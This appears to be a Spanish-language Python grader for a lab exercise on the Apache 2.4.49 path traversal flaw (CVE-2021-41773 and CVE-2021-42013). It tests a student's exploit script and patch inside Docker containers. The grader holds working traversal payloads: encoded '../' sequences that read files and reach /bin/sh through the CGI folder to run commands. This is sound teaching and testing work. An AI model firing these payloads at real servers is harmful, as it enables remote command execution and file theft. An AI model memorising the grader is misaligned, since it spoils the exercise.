"""El fallo de Apache 2.4.49: el programa que lo demuestra y la web arreglada (unidad 5)."""

from __future__ import annotations

import tempfile
from pathlib import Path
from typing import Iterator

import preparar as p

from .base import Fallo
from .contenedores import MARCA, docker
from .montaje import Montaje

ARREGLADA = "FROM httpd:2.4.72"  # la que usa el corrector para ver si explotar.py sabe decir que no
PRUEBA = "/srv/prueba.txt"
SUBIDAS = (".%2e", "%2e%2e", "%%32%65%%32%65", ".%%32%65")  # CVE-2021-41773 y CVE-2021-42013


def construir(ficheros: dict[str, str]) -> str:
    """La imagen de la web con estos ficheros."""
    with tempfile.TemporaryDirectory() as tmp:
        for ruta, texto in ficheros.items():
            (Path(tmp) / ruta).parent.mkdir(parents=True, exist_ok=True)
            (Path(tmp) / ruta).write_text(texto, encoding="utf-8", newline="\n")
        r = docker("build", "-q", "--label", MARCA, tmp, espera=600)
    if r.codigo:
        raise Fallo(f"Dockerfile: no se construye ({r.motivo})")
    return r.salida.strip().splitlines()[-1]


class Escena:
    def __init__(self, m: Montaje, prueba: str) -> None:
        self.m, self.prueba = m, prueba
        self.red, _ = m.red()
        self.atacante = m.equipo("atacante", self.red)

    def web(self, nombre: str, ficheros: dict[str, str]) -> None:
        web = self.m.contenedor(construir(ficheros), self.red, "", "--network-alias", nombre, permisos=("SETUID", "SETGID", "CHOWN"), antes={PRUEBA: self.prueba + "\n"})
        listo = self.pedir(f"http://{nombre}/", "--retry", "15", "--retry-delay", "1", "--retry-all-errors", "--max-time", "20")
        if listo.codigo:
            registro = docker("logs", web)
            raise Fallo("web.conf o Dockerfile: la web no arranca: " + ((registro.error + registro.salida).strip().splitlines() or ["sin mensajes"])[0][-250:])

    def pedir(self, direccion: str, *opciones: str):
        return self.m.ejecutar(self.atacante, "curl", "-s", "--path-as-is", "--max-time", "10", *opciones, direccion, segundos=40)

    def explotar(self, *args: str):
        return self.m.ejecutar(self.atacante, "python3", "/practica/explotar.py", *args, segundos=25)


def explotar_mal(programa: str, cambios: dict[str, str], donde: str) -> Iterator[str]:
    web = p.u5_e1_web(cambios)
    documentos, programas = f"/{cambios['DOCUMENTOS']}/", f"/{cambios['PROGRAMAS']}/"
    with Montaje() as m:
        e = Escena(m, cambios["PRUEBA"])
        m.copiar(e.atacante, "/practica/explotar.py", programa)
        e.web("antigua", web)
        e.web("nueva", {**web, "Dockerfile": web["Dockerfile"].replace("FROM httpd:2.4.49", ARREGLADA)})
        pruebas = ((("leer", documentos, PRUEBA), cambios["PRUEBA"]), (("leer", documentos, "/etc/hostname"), None),
                   (("ejecutar", programas, "id -un"), "daemon"), (("ejecutar", programas, f"cat {PRUEBA} | tr a-z A-Z; echo 'a  b'"), cambios["PRUEBA"].upper() + "\na  b"))
        for (accion, carpeta, dato), bien in pruebas:
            r = e.explotar(accion, f"http://antigua{carpeta}", dato)
            if r.codigo and "No vulnerable" in r.salida:
                yield f"{donde}: con «{accion}» dice que un servidor vulnerable no lo es"
                break
            if r.codigo:
                yield f"{donde}: con «{accion}» termina con un error: {r.motivo}"
                break
            if bien is not None and r.salida.strip() != bien:
                yield f"{donde}: con {accion} «{dato}» no escribe lo que contesta el servidor (escribe «{r.salida.strip()[:60]}»)"
        for accion, carpeta, dato in (("leer", documentos, PRUEBA), ("ejecutar", programas, "id -un")):
            r = e.explotar(accion, f"http://nueva{carpeta}", dato)
            if "No vulnerable" not in r.salida:
                yield f"{donde}: con «{accion}» y un Apache arreglado tiene que escribir «No vulnerable»" + (f", y termina con un error: {r.motivo}" if r.codigo else "")


def _entra(e: Escena, nombre: str, cambios: dict[str, str]) -> bool:
    """Si el fallo todavía se puede usar en esa web, con cualquiera de sus dos variantes."""
    for subida in SUBIDAS:
        camino = "/".join([subida] * 8)
        if e.prueba in e.pedir(f"http://{nombre}/{cambios['DOCUMENTOS']}/{camino}{PRUEBA}").salida:
            return True
        if e.prueba in e.pedir(f"http://{nombre}/{cambios['PROGRAMAS']}/{camino}/bin/sh", "--data", f"echo Content-Type: text/plain; echo; cat {PRUEBA}").salida:
            return True
    return False


def _averias(e: Escena, nombre: str, cambios: dict[str, str]) -> Iterator[str]:
    """Lo que la web ya no hace y tenía que seguir haciendo."""
    if "Citas del Hospital Valdesol" not in e.pedir(f"http://{nombre}/").salida:
        yield "la página principal ya no se ve"
    if "tarjeta sanitaria" not in e.pedir(f"http://{nombre}/{cambios['DOCUMENTOS']}/preparacion.txt").salida:
        yield f"/{cambios['DOCUMENTOS']}/preparacion.txt ya no se puede leer"
    if "Cita pedida: especialidad=ojos" not in e.pedir(f"http://{nombre}/{cambios['PROGRAMAS']}/pedir.sh", "--data", "especialidad=ojos").salida:
        yield "ya no se puede pedir una cita"


def arreglo_mal(dockerfile: str, conf: str, cambios: dict[str, str]) -> Iterator[str]:
    """Cada arreglo tiene que bastar por sí solo: la versión nueva con los permisos de antes, y los permisos nuevos con la versión de antes."""
    original = p.u5_e1_web(cambios)
    with Montaje() as m:
        e = Escena(m, cambios["PRUEBA"])
        e.web("todo", {**original, "Dockerfile": dockerfile, "web.conf": conf})
        if averias := list(_averias(e, "todo", cambios)):
            yield from (f"con tu Dockerfile y tu web.conf, {a}" for a in averias)
            return
        e.web("version", {**original, "Dockerfile": dockerfile})
        if _entra(e, "version", cambios):
            yield "Dockerfile: la versión de Apache que usas todavía tiene el fallo"
        e.web("permisos", {**original, "web.conf": conf})
        if _entra(e, "permisos", cambios):
            yield "web.conf: con esos permisos, una versión con el fallo todavía deja salir de las carpetas de la web"
